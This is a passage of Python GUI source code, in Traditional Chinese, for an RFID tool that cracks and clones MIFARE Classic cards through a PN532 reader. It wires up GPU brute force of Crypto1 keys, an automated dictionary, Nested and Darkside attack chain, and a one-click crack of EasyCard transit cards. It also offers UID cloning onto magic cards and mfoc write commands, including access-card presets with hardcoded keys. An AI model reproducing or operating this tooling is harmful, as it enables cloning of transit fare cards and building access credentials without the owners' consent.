        self.bar = QProgressBar(); self.bar.setRange(0, 1); self.bar.setValue(0)
        barrow.addWidget(self.bar, 1)
        self.btn_stop = QPushButton("停止")
        self.btn_stop.clicked.connect(self.act_stop_card)
        barrow.addWidget(self.btn_stop)
        lv.addLayout(barrow)
        lv.addStretch(1)
        split.addWidget(left)

        # 右：扇區表 + hex 檢視
        right = QWidget(); rv = QVBoxLayout(right); rv.setSpacing(8)
        self.table = QTableWidget(0, 4)
        self.table.setHorizontalHeaderLabels(["扇區", "KeyA", "KeyB", "狀態"])
        self.table.horizontalHeader().setSectionResizeMode(QHeaderView.Stretch)
        self.table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.table.setAlternatingRowColors(True)
        self.table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.table.itemSelectionChanged.connect(self.on_sector_select)
        rv.addWidget(self.table, 2)
        self.hexview = QTextEdit(); self.hexview.setReadOnly(True)
        self.hexview.setPlaceholderText("讀取後顯示資料內容…")
        rv.addWidget(self.hexview, 3)
        split.addWidget(right)
        split.setSizes([300, 740])

        # --- 底部紀錄 ---
        logbox = QGroupBox("訊息紀錄")
        ll = QVBoxLayout(logbox)
        self.logview = QTextEdit(); self.logview.setReadOnly(True)
        self.logview.setFixedHeight(130)
        ll.addWidget(self.logview)
        root.addWidget(logbox)
        self.tabs.addTab(page1, "卡片讀寫")

        page2 = QWidget()
        self._build_crack_tab(page2)
        self.tabs.addTab(page2, "進階破解 (GPU)")

        page3 = QWidget()
        self._build_engine_tab(page3)
        self.tabs.addTab(page3, "破解引擎")

        page4 = QWidget()
        self._build_dual_freq_tab(page4)
        self.tabs.addTab(page4, "雙頻檢測")

        page5 = QWidget()
        self._build_vendor_tab(page5)
        self.tabs.addTab(page5, "官方指令")

        self.refresh_ports()
        self._set_op_buttons(False)

    # ---------- 進階破解分頁 ----------
    def _build_crack_tab(self, page):
        v = QVBoxLayout(page); v.setSpacing(8)

        st = QGroupBox("GPU 後端"); sg = QHBoxLayout(st)
        self.lbl_gpu = QLabel("偵測中…"); self.lbl_gpu.setObjectName("dim")
        sg.addWidget(self.lbl_gpu); sg.addStretch(1)
        btn_info = QPushButton("重新偵測"); btn_info.clicked.connect(self.refresh_gpu_info)
        sg.addWidget(btn_info)
        v.addWidget(st)

        din = QGroupBox("keystream 資料（每行一組：IN:KS，或只填 KS = 零輸入）")
        dg = QVBoxLayout(din)
        self.txt_ksdata = QPlainTextEdit()
        self.txt_ksdata.setPlaceholderText(
            "# 格式: 輸入字組:keystream字組（皆為 8 位 hex）\n"
            "# 例: 12345678:03E1B18F\n"
            "# 只填 keystream（零輸入）: 03E1B18F\n"
            "# 建議至少 2 組（64 位元）以唯一鎖定金鑰")
        self.txt_ksdata.setFixedHeight(100)
        dg.addWidget(self.txt_ksdata)
        hint = QLabel("IN = 輸入字組（已知的明文/回授內容）；KS = 對應 keystream 字組。"
                      "2 組字組即 64 位元約束，全空間搜尋結果近乎唯一（誤報率 2^-16）。")
        hint.setObjectName("dim"); hint.setWordWrap(True)
        dg.addWidget(hint)
        v.addWidget(din)

        mode = QGroupBox("搜尋模式"); mg = QGridLayout(mode)
        self.rb_verify = QRadioButton("候選清單驗證（載入金鑰檔逐筆 GPU 比對）")
        self.rb_brute  = QRadioButton("範圍 / 全空間搜尋（分段執行，可隨時停止）")
        self.rb_brute.setChecked(True)
        mg.addWidget(self.rb_verify, 0, 0, 1, 2)
        mg.addWidget(self.rb_brute, 1, 0, 1, 2)
        self.btn_candfile = QPushButton("選擇候選金鑰檔…")
        self.btn_candfile.clicked.connect(self.pick_candidate_file)
        self.lbl_candfile = self._dim_label("（未選擇）")
        mg.addWidget(self.btn_candfile, 2, 0); mg.addWidget(self.lbl_candfile, 2, 1)
        mg.addWidget(QLabel("起始金鑰"), 3, 0)
        self.txt_start = QLineEdit("0")
        mg.addWidget(self.txt_start, 3, 1)
        mg.addWidget(QLabel("搜尋數量"), 4, 0)
        self.txt_count = QLineEdit(str(2 ** 48))
        mg.addWidget(self.txt_count, 4, 1)
        v.addWidget(mode)

        run = QHBoxLayout()
        self.btn_gpu_start = QPushButton("開始 GPU 搜尋"); self.btn_gpu_start.setObjectName("primary")
        self.btn_gpu_start.clicked.connect(self.act_gpu_start)
        self.btn_gpu_stop  = QPushButton("停止")
        self.btn_gpu_stop.clicked.connect(self.act_gpu_stop)
        run.addWidget(self.btn_gpu_start); run.addWidget(self.btn_gpu_stop); run.addStretch(1)
        v.addLayout(run)
        self.bar_gpu = QProgressBar(); self.bar_gpu.setRange(0, 1); self.bar_gpu.setValue(0)
        v.addWidget(self.bar_gpu)

        res = QGroupBox("結果"); rg = QVBoxLayout(res)
        self.txt_gpuresult = QPlainTextEdit(); self.txt_gpuresult.setReadOnly(True)
        self.txt_gpuresult.setPlaceholderText("命中的金鑰會列在這裡…")
        rg.addWidget(self.txt_gpuresult)
        v.addWidget(res, 1)
        self.refresh_gpu_info()

    def refresh_gpu_info(self):
        try:
            kind, desc = gpu_backend_info()
            extra = "（可執行全空間搜尋）" if kind == "cuda" else "（建議編譯 CUDA kernel）"
            self.lbl_gpu.setText(f"後端: {kind} — {desc} {extra}")
        except Exception as e:
            self.lbl_gpu.setText(f"GPU 後端錯誤: {e}")

    def pick_candidate_file(self):
        path, _ = QFileDialog.getOpenFileName(self, "選擇候選金鑰檔", APP_DIR,
                                              "金鑰檔 (*.txt *.dic);;所有檔案 (*)")
        if path:
            self.cand_file = path
            self.lbl_candfile.setText(os.path.basename(path))

    def _parse_ks(self):
        ins, kss = [], []
        for line in self.txt_ksdata.toPlainText().splitlines():
            line = line.strip()
            if not line or line.startswith("#"): continue
            line = line.replace(" ", "").replace(",", ":").replace("-", ":")
            if ":" in line:
                a, b = line.split(":")[:2]
                if len(a) != 8 or len(b) != 8:
                    raise ValueError(f"格式錯誤（需 8 位 hex）: {line}")
                ins.append(int(a, 16)); kss.append(int(b, 16))
            else:
                if len(line) != 8:
                    raise ValueError(f"格式錯誤（需 8 位 hex）: {line}")
                ins.append(0); kss.append(int(line, 16))
        if len(kss) < 2:
            raise ValueError("至少需要 2 組字組（64 位元）才能唯一鎖定金鑰")
        return ins, kss

    def act_gpu_start(self):
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中"); return
        try:
            ins, kss = self._parse_ks()
        except ValueError as e:
            QMessageBox.warning(self, "資料格式", str(e)); return
        if self.rb_verify.isChecked():
            path = getattr(self, "cand_file", None)
            if not path:
                QMessageBox.warning(self, "候選清單", "請先選擇候選金鑰檔"); return
            raw = load_dictionary(path)
            if not raw:
                QMessageBox.warning(self, "候選清單", "檔案中沒有有效金鑰（每行需 12 位 hex）"); return
            keys_list = [int(k, 16) for k in raw]
            self._run("gpuverify", keys_list=keys_list, target=kss, in_words=ins)
        else:
            try:
                s = self.txt_start.text().strip()
                start = int(s, 16) if s.lower().startswith("0x") else int(s)
                count = int(self.txt_count.text().strip())
            except ValueError:
                QMessageBox.warning(self, "範圍", "起始/數量必須是整數（起始可用 0x 開頭）"); return
            if count < 1:
                QMessageBox.warning(self, "範圍", "數量必須 > 0"); return
            if count >= 2 ** 48 and start == 0:
                ret = QMessageBox.question(self, "全空間搜尋",
                    "即將掃描完整 2^48 空間（約 9-10 小時）。\n"
                    "期間請勿關機，可隨時按「停止」。\n\n確定開始？")
                if ret != QMessageBox.Yes: return
            self._run("gpubrute", start=start, count=count, target=kss, in_words=ins,
                      stop_flag=threading.Event())

    def act_gpu_stop(self):
        if self.stop_flag: self.stop_flag.set()
        self.log("已要求停止 GPU 搜尋（目前段落結束後生效）")

    # ---------- 破解引擎分頁 ----------
    def _build_engine_tab(self, page):
        v = QVBoxLayout(page); v.setSpacing(8)

        apg = QGroupBox("全自動破解（一鍵完成所有手段）")
        ag = QGridLayout(apg)
        self.chk_gpu = QCheckBox("啟用 GPU 階段（需在「進階破解」分頁填入 keystream 資料）")
        ag.addWidget(self.chk_gpu, 0, 0, 1, 2)
        ag.addWidget(QLabel("字典檔"), 1, 0)
        self.txt_eng_dict = QLineEdit(os.path.join(APP_DIR, "keys.dic"))
        ag.addWidget(self.txt_eng_dict, 1, 1)
        self.btn_pick_dict = QPushButton("瀏覽…")
        self.btn_pick_dict.clicked.connect(self.act_pick_dict)
        ag.addWidget(self.btn_pick_dict, 1, 2)
        self.btn_autopwn = QPushButton("開始全自動破解")
        self.btn_autopwn.setObjectName("primary")
        self.btn_autopwn.clicked.connect(self.act_autopwn)
        ag.addWidget(self.btn_autopwn, 2, 0, 1, 3)
        expl = self._dim_label(
            "流程：偵測 → 核心快掃 → 完整字典 → Nested（找到金鑰時）→ Darkside（無金鑰時）→ GPU（啟用且有資料時）。\n"
            "字典階段約 10 分鐘、Darkside 可能數小時，皆可隨時停止。")
        expl.setWordWrap(True)
        ag.addWidget(expl, 3, 0, 1, 3)
        v.addWidget(apg)

        ezy = QGroupBox("悠遊卡專用（社群金鑰 → 字典 → Darkside → Nested → 自動解讀餘額）")
        eg2 = QGridLayout(ezy)
        self.btn_easy = QPushButton("悠遊卡一鍵破解（全程唯讀，不改卡片內容）")
        self.btn_easy.setObjectName("primary")
        self.btn_easy.clicked.connect(self.act_easy)
        eg2.addWidget(self.btn_easy, 0, 0, 1, 2)
        note = self._dim_label(
            "僅供自己擁有或報廢的卡片。偵測到內容後：家門鎖只需「UID 複製」；完整票卡複製需 CUID 空白卡。")
        note.setWordWrap(True)
        eg2.addWidget(note, 1, 0, 1, 2)
        v.addWidget(ezy)

        st = QGroupBox("引擎狀態"); sg = QHBoxLayout(st)
        self.lbl_engine = QLabel("檢查中…"); self.lbl_engine.setObjectName("dim")
        sg.addWidget(self.lbl_engine); sg.addStretch(1)
        b = QPushButton("重新檢查"); b.clicked.connect(self.refresh_engines)
        sg.addWidget(b)
        v.addWidget(st)

        dkg = QGroupBox("Darkside（mfcuk）— 無需任何金鑰，破解第一把金鑰；僅弱 PRNG 卡適用，可能數小時")
        dg = QGridLayout(dkg)
        dg.addWidget(QLabel("扇區"), 0, 0)
        self.txt_eng_sector = QLineEdit("0"); dg.addWidget(self.txt_eng_sector, 0, 1)
        dg.addWidget(QLabel("採樣 ms"), 0, 2)
        self.txt_eng_s = QLineEdit("250"); dg.addWidget(self.txt_eng_s, 0, 3)
        dg.addWidget(QLabel("逾時 ms"), 0, 4)
        self.txt_eng_S = QLineEdit("250"); dg.addWidget(self.txt_eng_S, 0, 5)
        self.btn_eng_dark = QPushButton("開始 Darkside"); self.btn_eng_dark.setObjectName("primary")
        self.btn_eng_dark.clicked.connect(self.act_eng_darkside)
        dg.addWidget(self.btn_eng_dark, 1, 0, 1, 3)
        self.btn_eng_stop = QPushButton("停止引擎")
        self.btn_eng_stop.clicked.connect(self.act_eng_stop)
        dg.addWidget(self.btn_eng_stop, 1, 3, 1, 3)
        v.addWidget(dkg)

        nsg = QGroupBox("Nested（mfoc）— 已知一把金鑰 → 解出全部金鑰 + 完整 dump；速度快")
        ng = QGridLayout(nsg)
        ng.addWidget(QLabel("已知金鑰"), 0, 0)
        self.txt_eng_known = QLineEdit()
        self.txt_eng_known.setPlaceholderText("12 位 hex（留空則自動使用已找到的金鑰）")
        ng.addWidget(self.txt_eng_known, 0, 1)
        self.btn_eng_nested = QPushButton("開始 Nested"); self.btn_eng_nested.setObjectName("primary")
        self.btn_eng_nested.clicked.connect(self.act_eng_nested)
        ng.addWidget(self.btn_eng_nested, 0, 2)
        expl = self._dim_label(
            "mfoc 會嘗試內建預設金鑰 + 我們的字典（keys.dic）+ 你提供的金鑰，"
            "成功後以 nested 攻擊解出所有扇區，並輸出完整 dump（完成後自動載入本工具）。")
        expl.setWordWrap(True)
        ng.addWidget(expl, 1, 0, 1, 3)
        v.addWidget(nsg)

        warn = self._dim_label(
            "注意：引擎執行時會暫時接管 COM 埠（本工具自動斷開、結束後自動重連）。\n"
            "Darkside 只對舊世代（弱 PRNG）卡片有效；強化卡需先取得認證資料。")
        warn.setWordWrap(True)
        v.addWidget(warn)

        out = QGroupBox("引擎輸出"); og = QVBoxLayout(out)
        self.txt_eng_out = QPlainTextEdit(); self.txt_eng_out.setReadOnly(True)
        og.addWidget(self.txt_eng_out)
        v.addWidget(out, 1)
        self.refresh_engines()

    def refresh_engines(self):
        need = ["mfoc.exe", "mfcuk.exe", "libnfc.dll", "libusb0.dll"]
        missing = [f for f in need if not os.path.exists(os.path.join(ENGINE_DIR, f))]
        if missing:
            self.lbl_engine.setText(f"引擎不完整，缺少: {', '.join(missing)}")
            self.lbl_engine.setObjectName("bad")
        else:
            self.lbl_engine.setText(f"mfoc ✓ mfcuk ✓  引擎目錄: {ENGINE_DIR}")
            self.lbl_engine.setObjectName("ok")
        self._style(self.lbl_engine)

    def act_pick_dict(self):
        path, _ = QFileDialog.getOpenFileName(self, "選擇字典檔", APP_DIR,
                                              "字典檔 (*.dic *.txt);;所有檔案 (*)")
        if path:
            self.txt_eng_dict.setText(path)

    def act_autopwn(self):
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中"); return
        device = self.combo_port.currentData()
        if not device:
            QMessageBox.warning(self, "裝置", "請先選擇序列埠"); return
        dictfile = self.txt_eng_dict.text().strip() or None
        use_gpu = self.chk_gpu.isChecked()
        ks_t = ks_i = None
        if use_gpu:
            try:
                ins, kss = self._parse_ks()
                ks_t, ks_i = kss, ins
            except ValueError as e:
                self.log(f"GPU 已啟用但 keystream 資料無效（{e}）——GPU 階段將略過")
        ret = QMessageBox.question(self, "全自動破解",
            "流程：偵測 → 核心快掃 → 完整字典 → Nested → Darkside → GPU（如啟用）\n"
            "字典階段約 10 分鐘；Darkside 可能數小時；皆可隨時停止。\n\n開始？")
        if ret != QMessageBox.Yes: return
        self._close_port_for_engine()
        self._run("autopwn", device=device, dictfile=dictfile, use_gpu=use_gpu,
                  ks_target=ks_t, ks_in=ks_i,
                  outdump=os.path.join(APP_DIR, "mfoc_dump.bin"),
                  stop_flag=threading.Event())

    def act_easy(self):
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中"); return
        device = self.combo_port.currentData()
        if not device:
            QMessageBox.warning(self, "裝置", "請先選擇序列埠"); return
        dictfile = self.txt_eng_dict.text().strip() or None
        ret = QMessageBox.question(self, "悠遊卡一鍵破解",
            "流程：悠遊卡社群金鑰 → 完整字典（約 60 分） → Darkside → Nested\n"
            "全程唯讀，不會更改卡片內容。\n\n"
            "請確認感應區上是你要破解的卡片。開始？")
        if ret != QMessageBox.Yes: return
        self._close_port_for_engine()
        self._run("easycard", device=device, dictfile=dictfile,
                  outdump=os.path.join(APP_DIR, "mfoc_dump.bin"),
                  stop_flag=threading.Event())

    def _close_port_for_engine(self):
        if self.pn532 and self.pn532.is_open:
            try: self.pn532.close()
            except Exception: pass
            self.lbl_dev.setText("未連接（引擎使用中）")
            self.lbl_dev.setObjectName("dim"); self._style(self.lbl_dev)
            self.btn_connect.setText("連接")
            self.log("已釋放 COM 埠給破解引擎")

    def _reconnect_after_engine(self):
        try:
            port = self.combo_port.currentData()
            if not port: return
            self.pn532 = PN532(port, 115200)
            self.pn532.open()
            self.card = MifareCard(self.pn532)
            fw = self.pn532.firmware_version()
            self.lbl_dev.setText("● PN532 v" + (fw["ver"] if fw else "?"))
            self.lbl_dev.setObjectName("ok"); self._style(self.lbl_dev)
            self.btn_connect.setText("斷開")
            self.log("已重新連接讀卡機")
        except Exception as e:
            self.log(f"自動重連失敗，可手動按「連接」: {e}")

    def act_eng_darkside(self):
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中"); return
        try:
            sector = int(self.txt_eng_sector.text().strip())
            s250 = int(self.txt_eng_s.text().strip())
            S250 = int(self.txt_eng_S.text().strip())
        except ValueError:
            QMessageBox.warning(self, "參數", "扇區/採樣/逾時必須是整數"); return
        device = self.combo_port.currentData()
        if not device:
            QMessageBox.warning(self, "裝置", "請先選擇序列埠"); return
        self._close_port_for_engine()
        self._run("eng_darkside", sector=sector, s250=s250, S250=S250,
                  device=device, stop_flag=threading.Event())

    def act_eng_nested(self):
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中"); return
        device = self.combo_port.currentData()
        if not device:
            QMessageBox.warning(self, "裝置", "請先選擇序列埠"); return
        k = self.txt_eng_known.text().strip().lower()
        if len(k) != 12 or any(c not in "0123456789abcdef" for c in k):
            found_k = None
            for s, v in (self.keys_found or {}).items():
                if v["A"]: found_k = v["A"].hex(); break
                if v["B"]: found_k = v["B"].hex(); break
            if found_k:
                k = found_k
                self.log(f"未填金鑰，自動使用已知金鑰 {k.upper()}")
            else:
                QMessageBox.warning(self, "已知金鑰",
                    "請輸入 12 位 hex 的已知金鑰，或先用「金鑰檢查」找到一把"); return
        outdump = os.path.join(APP_DIR, "mfoc_dump.bin")
        self._close_port_for_engine()
        self._run("eng_nested", known_key=k, outdump=outdump,
                  device=device, stop_flag=threading.Event())

    def act_eng_stop(self):
        if self.stop_flag: self.stop_flag.set()
        w = self.worker
        if w is not None and getattr(w, "proc", None) is not None:
            try:
                w.proc.kill()
                self.log("已強制結束引擎程式")
            except Exception:
                pass

    def act_stop_card(self):
        if self.stop_flag: self.stop_flag.set()
        self.log("已要求停止（目前認證/區塊步驟結束後生效）")

    def act_diff(self):
        if not self.dump:
            QMessageBox.information(self, "比較", "請先讀取或載入一份 Dump 作為基準"); return
        path, _ = QFileDialog.getOpenFileName(self, "選擇要比較的 Dump", APP_DIR,
                                              "Dump 檔 (*.dump *.bin);;所有檔案 (*)")
        if not path: return
        with open(path, "rb") as f: other = f.read()
        if len(other) != len(self.dump):
            QMessageBox.warning(self, "比較",
                f"大小不同（{len(self.dump)} vs {len(other)} bytes），無法逐塊比較"); return
        nb = len(self.dump) // 16
        diffs = [b for b in range(nb) if self.dump[b*16:(b+1)*16] != other[b*16:(b+1)*16]]
        lines = [f"與 {os.path.basename(path)} 比較：{len(diffs)}/{nb} 塊不同", ""]
        for b in diffs[:16]:
            a1 = self.dump[b*16:(b+1)*16]; a2 = other[b*16:(b+1)*16]
            lines.append(f"塊 {b:3d}:")
            lines.append(f"  本工具: {a1.hex(' ')}")
            lines.append(f"  檔案  : {a2.hex(' ')}")
        if len(diffs) > 16:
            lines.append(f"... 其餘 {len(diffs)-16} 塊省略")
        if not diffs:
            lines.append("兩份內容完全一致")
        QMessageBox.information(self, "Dump 比較", "\n".join(lines))
        self.log(f"Dump 比較：{len(diffs)}/{nb} 塊不同")

    def act_uid_clone(self):
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中"); return
        t = self.txt_srcuid.text().strip().replace(" ", "")
        if len(t) != 8 or any(c not in "0123456789abcdefABCDEF" for c in t):
            QMessageBox.warning(self, "UID", "請輸入 8 位 hex 的來源 UID（4 byte）"); return
        if not self.pn532 or not self.pn532.is_open:
            QMessageBox.warning(self, "未連接", "請先連接讀卡機"); return
        ret = QMessageBox.question(self, "UID 複製",
            "請確認感應區上是【全新的 CUID/GEN2 空白魔術卡】。\n"
            "（來源卡放上會被自動略過；非出廠預設狀態的卡會寫入失敗）\n\n繼續？")
        if ret != QMessageBox.Yes: return
        src = bytes.fromhex(t)
        sak = getattr(self, "last_sak", 0x08)
        atqa = getattr(self, "last_atqa", b"\x04\x00")
        self._run("uidclone", src_uid=src, sak=sak, atqa=atqa)

    # ---------- 官方指令分頁（vendor mfoc 旗標直打） ----------
    def _build_vendor_tab(self, page):
        v = QVBoxLayout(page); v.setSpacing(8)

        prm = QGroupBox("參數（各按鈕取用對應欄位）")
        pg = QGridLayout(prm)
        pg.addWidget(QLabel("卡號 / UID"), 0, 0)
        self.txt_vendor_cardno = QLineEdit()
        self.txt_vendor_cardno.setPlaceholderText("8 位 hex（寫卡號用，如 4A39BA67）")
        pg.addWidget(self.txt_vendor_cardno, 0, 1)
        pg.addWidget(QLabel("Dump 檔"), 1, 0)
        self.txt_vendor_dump = QLineEdit()
        self.txt_vendor_dump.setPlaceholderText("寫入來源 dump（-W）")
        pg.addWidget(self.txt_vendor_dump, 1, 1)
        btn_d = QPushButton("瀏覽…"); btn_d.clicked.connect(self.act_pick_vendor_dump)
        pg.addWidget(btn_d, 1, 2)
        pg.addWidget(QLabel("扇區"), 2, 0)
        self.txt_vendor_sector = QLineEdit("0")
        pg.addWidget(self.txt_vendor_sector, 2, 1)
        pg.addWidget(QLabel("-n 起點"), 2, 2)
        self.txt_vendor_n = QLineEdit("0")
        pg.addWidget(self.txt_vendor_n, 2, 3)
        pg.addWidget(QLabel("金鑰檔 (-m)"), 3, 0)
        self.txt_vendor_keydb = QLineEdit()
        self.txt_vendor_keydb.setPlaceholderText("密鑰檔（官方 key.bin 本地化；留空用 APP_DIR\\key.bin）")
        pg.addWidget(self.txt_vendor_keydb, 3, 1)
        btn_k = QPushButton("瀏覽…"); btn_k.clicked.connect(self.act_pick_vendor_keydb)
        pg.addWidget(btn_k, 3, 2)
        v.addWidget(prm)

        rd = QGroupBox("讀取／資訊（不改卡）")
        rg = QGridLayout(rd)
        rb = [
            ("讀卡號（-e 1）",        lambda: self._vb_plain(["-e", "1"])),
            ("讀 ID 卡（-r 1）",      lambda: self._vb_plain(["-r", "1"])),
            ("快速讀（-H 1）",        lambda: self._vb_plain(["-H", "1"])),
            ("爆破全加密（-R 1）",    lambda: self._vb_plain(["-R", "1"])),
            ("無漏洞卡（-X 22）",     lambda: self._vb_plain(["-X", "22"])),
            ("讀中國身分證（-I true）", lambda: self._vb_plain(["-I", "true"])),
            ("金鑰檔解卡（-m -n）",   self._vb_keydb),
        ]
        for i, (text, builder) in enumerate(rb):
            b = QPushButton(text); b.clicked.connect(lambda _, bb=builder: self.act_vendor(bb))
            rg.addWidget(b, i // 3, i % 3)
        v.addWidget(rd)

        wr = QGroupBox("寫入類（會動到卡片，按下先確認）")
        wg = QGridLayout(wr)
        wb = [
            ("全寫回（-H 1 -W）",     self._vb_full_write),
            ("格式化回寫（-F 1 -W）", self._vb_format_write),
            ("單扇區寫（-W -s）",     self._vb_sector_write),
            ("GDM/amiibo（-g 3 -W）", self._vb_gdm_write),
            ("寫 UID（-Z 1）",        lambda: self._vb_plain(["-Z", "1"])),
            ("鎖 UFUID（-U true）",   lambda: self._vb_plain(["-U", "true"])),
            ("寫卡號 hex（-k 1234… -q 1）", self._vb_writeid_hex),
            ("寫卡號 dec（-w）",      self._vb_writeid_dec),
            ("親臨卡（-Q 2 -j 2）",   lambda: self._vb_plain(["-Q", "2", "-j", "2"])),
            ("親臨 18（-Q 3 -j 3 + 兩把金鑰）", self._vb_qinlin18),
        ]
        for i, (text, builder) in enumerate(wb):
            b = QPushButton(text); b.setObjectName("danger")
            b.clicked.connect(lambda _, bb=builder: self.act_vendor(bb))
            wg.addWidget(b, i // 3, i % 3)
        v.addWidget(wr)

        note = self._dim_label(
            "vendor mfoc.exe（rfidfans build）旗標直打，對應官方 APK 主控台 40 按鈕中可在 Windows 重現者。\n"
            "官方表缺 -u（idnickfile）/-i（HID）/-d（hex ID）——本 build 無此三旗標。\n"
            "執行期間自動釋放 COM 埠給 mfoc，結束後自動重連。寫入來源為空檔時 mfoc 會無聲跳過——先確認檔案非 0 bytes。")
        note.setWordWrap(True)
        v.addWidget(note)

        out = QGroupBox("指令輸出"); og = QVBoxLayout(out)
        self.txt_vendor_out = QPlainTextEdit(); self.txt_vendor_out.setReadOnly(True)
        og.addWidget(self.txt_vendor_out)
        stoprow = QHBoxLayout()
        self.btn_vendor_stop = QPushButton("停止"); self.btn_vendor_stop.clicked.connect(self.act_eng_stop)
        stoprow.addWidget(self.btn_vendor_stop); stoprow.addStretch(1)
        og.addLayout(stoprow)
        v.addWidget(out, 1)

    def act_pick_vendor_dump(self):
        path, _ = QFileDialog.getOpenFileName(self, "選擇 Dump 檔（寫入來源）", APP_DIR,
                                              "Dump 檔 (*.dump *.bin);;所有檔案 (*)")
        if path:
            self.txt_vendor_dump.setText(path)

    def act_pick_vendor_keydb(self):
        path, _ = QFileDialog.getOpenFileName(self, "選擇密鑰檔", APP_DIR,
                                              "金鑰檔 (*.bin *.key *.txt);;所有檔案 (*)")
        if path:
            self.txt_vendor_keydb.setText(path)

    def _v_outdump(self):
        return os.path.join(APP_DIR, "vendor_dump.bin")

    def _vb_plain(self, args):
        """不需要任何欄位的 builder"""
        return args, self._v_outdump(), False

    def _vb_keydb(self):
        p = self.txt_vendor_keydb.text().strip()
        if not p:
            p = os.path.join(APP_DIR, "key.bin")
        if not os.path.exists(p):
            raise ValueError("金鑰檔不存在——請瀏覽選擇（或放 key.bin 到程式目錄）")
        n = self.txt_vendor_n.text().strip() or "0"
        if not n.isdigit():
            raise ValueError("-n 起點必須是整數")
        return ["-m", p, "-n", n], self._v_outdump(), False

    def _vb_dump(self):
        p = self.txt_vendor_dump.text().strip()
        if not p or not os.path.exists(p):
            raise ValueError("請先選擇有效的 Dump 檔（寫入來源）")
        return p

    def _vb_full_write(self):
        p = self._vb_dump()
        if os.path.getsize(p) == 0:
            raise ValueError("Dump 檔是 0 bytes——mfoc 會無聲寫空，請換有效的來源")
        b0 = open(p, "rb").read(16)
        if len(b0) >= 5:
            bcc = b0[0] ^ b0[1] ^ b0[2] ^ b0[3]
            if bcc != b0[4]:
                ret = QMessageBox.question(self, "BCC 檢查",
                    "來源 Dump 的 block0 BCC 檢查未通過\n"
                    "(UID0⊕UID1⊕UID2⊕UID3 ≠ byte 4)\n"
                    "官方寫回前會驗這個——BCC 錯的 UID 通常寫不進卡。\n\n仍要寫入？")
                if ret != QMessageBox.Yes:
                    return None
        return ["-H", "1", "-W", p], self._v_outdump(), True

    def _vb_format_write(self):
        p = self._vb_dump()
        return ["-F", "1", "-W", p], self._v_outdump(), True

    def _vb_sector_write(self):
        p = self._vb_dump()
        s = self.txt_vendor_sector.text().strip()
        if not s.isdigit():
            raise ValueError("扇區必須是整數")
        return ["-W", p, "-s", s], self._v_outdump(), True

    def _vb_gdm_write(self):
        p = self._vb_dump()
        return ["-g", "3", "-W", p], self._v_outdump(), True

    def _vb_writeid_hex(self):
        t = self.txt_vendor_cardno.text().strip().replace(" ", "")
        if len(t) != 8 or any(c not in "0123456789abcdefABCDEF" for c in t):
            raise ValueError("卡號需為 8 位 hex（4 byte UID）")
        return ["-k", "1234" + t.upper(), "-q", "1"], self._v_outdump(), True

    def _vb_writeid_dec(self):
        t = self.txt_vendor_cardno.text().strip()
        if not t.isdigit():
            raise ValueError("十進位卡號只含數字")
        return ["-w", t], self._v_outdump(), True

    def _vb_qinlin18(self):
        return ["-Q", "3", "-j", "3",
                "-k", "2612C6DE84CA", "-k", "707B11FC1481"], self._v_outdump(), False

    def act_vendor(self, builder):
        """builder() → (args, outdump, destructive)；None = 使用者取消"""
        if self.worker and self.worker.isRunning():
            QMessageBox.information(self, "忙碌", "目前有操作進行中"); return
        device = self.combo_port.currentData()
        if not device:
            QMessageBox.warning(self, "裝置", "請先選擇序列埠"); return
        if not os.path.exists(os.path.join(ENGINE_DIR, "mfoc.exe")):
            QMessageBox.warning(self, "引擎", f"找不到 {ENGINE_DIR}\\mfoc.exe"); return
        try:
            built = builder()
        except ValueError as e:
            QMessageBox.warning(self, "參數", str(e)); return
        if built is None:
            return
        args, outdump, destructive = built
        if "-O" not in args:
            args = args + ["-O", outdump]
        label = " ".join(args)
        if destructive:
            ret = QMessageBox.question(self, "寫入確認",
                f"即將執行（會動到卡片）：\n\nmfoc {label}\n\n繼續？")
            if ret != QMessageBox.Yes: return
        self._close_port_for_engine()
        self._run("vendorcmd", device=device, args=args, outdump=outdump, label=label)

    def _big_label(self, t):
        l = QLabel(t); l.setObjectName("big"); l.setTextInteractionFlags(Qt.TextSelectableByMouse)
        return l
    def _dim_label(self, t):
        l = QLabel(t); l.setObjectName("dim"); l.setTextInteractionFlags(Qt.TextSelectableByMouse)
        return l

    # ---------- 雙頻檢測分頁 ----------
    def _build_dual_freq_tab(self, page):
        v = QVBoxLayout(page); v.setSpacing(8)

        hf = QGroupBox("HF 13.56 MHz（IC）——可經 PN532 連線實測")
        hg = QGridLayout(hf)
        self.lbl_hf_state = self._dim_label("未查詢")
        self.btn_hf_query = QPushButton("查詢高頻狀態")
        self.btn_hf_query.clicked.connect(self.act_dual_hf)
        hg.addWidget(QLabel("狀態"), 0, 0); hg.addWidget(self.lbl_hf_state, 0, 1)
        hg.addWidget(self.btn_hf_query, 0, 2)
        self.lbl_hf_detail = self._dim_label("連接後按「查詢高頻狀態」取得控制器資訊")
        hg.addWidget(self.lbl_hf_detail, 1, 0, 1, 3)
        v.addWidget(hf)

        lf = QGroupBox("LF 125 kHz（ID）——經自訂 D4/D5 協定實測")
        lg = QGridLayout(lf)
        self.lbl_lf_state = self._dim_label("未實測")
        lg.addWidget(QLabel("狀態"), 0, 0); lg.addWidget(self.lbl_lf_state, 0, 1)
        lg.addWidget(QLabel(
            "1. 讀卡機通電並連接後，將已知正常的 125 kHz 測試標籤放在 ID 感應區\n"
            "2. 按「實測低頻讀取」：程式經 A5→D4 AC 序列讀取，解析頻率碼與卡號\n"
            "頻率碼 0xAA=125K、0xAB=250K、0xAC=375K、0xAD=500K、0xAE=750K\n"
            "卡號與頻率皆為 0＝天線上未偵測到卡（非斷線）"), 1, 0, 1, 3)
        self.btn_lf_read = QPushButton("實測低頻讀取")
        self.btn_lf_read.clicked.connect(self.act_dual_lf_read)
        lg.addWidget(self.btn_lf_read, 2, 0)
        self.lbl_lf_detail = self._dim_label("尚未實測")
        lg.addWidget(self.lbl_lf_detail, 3, 0, 1, 3)
        v.addWidget(lf)

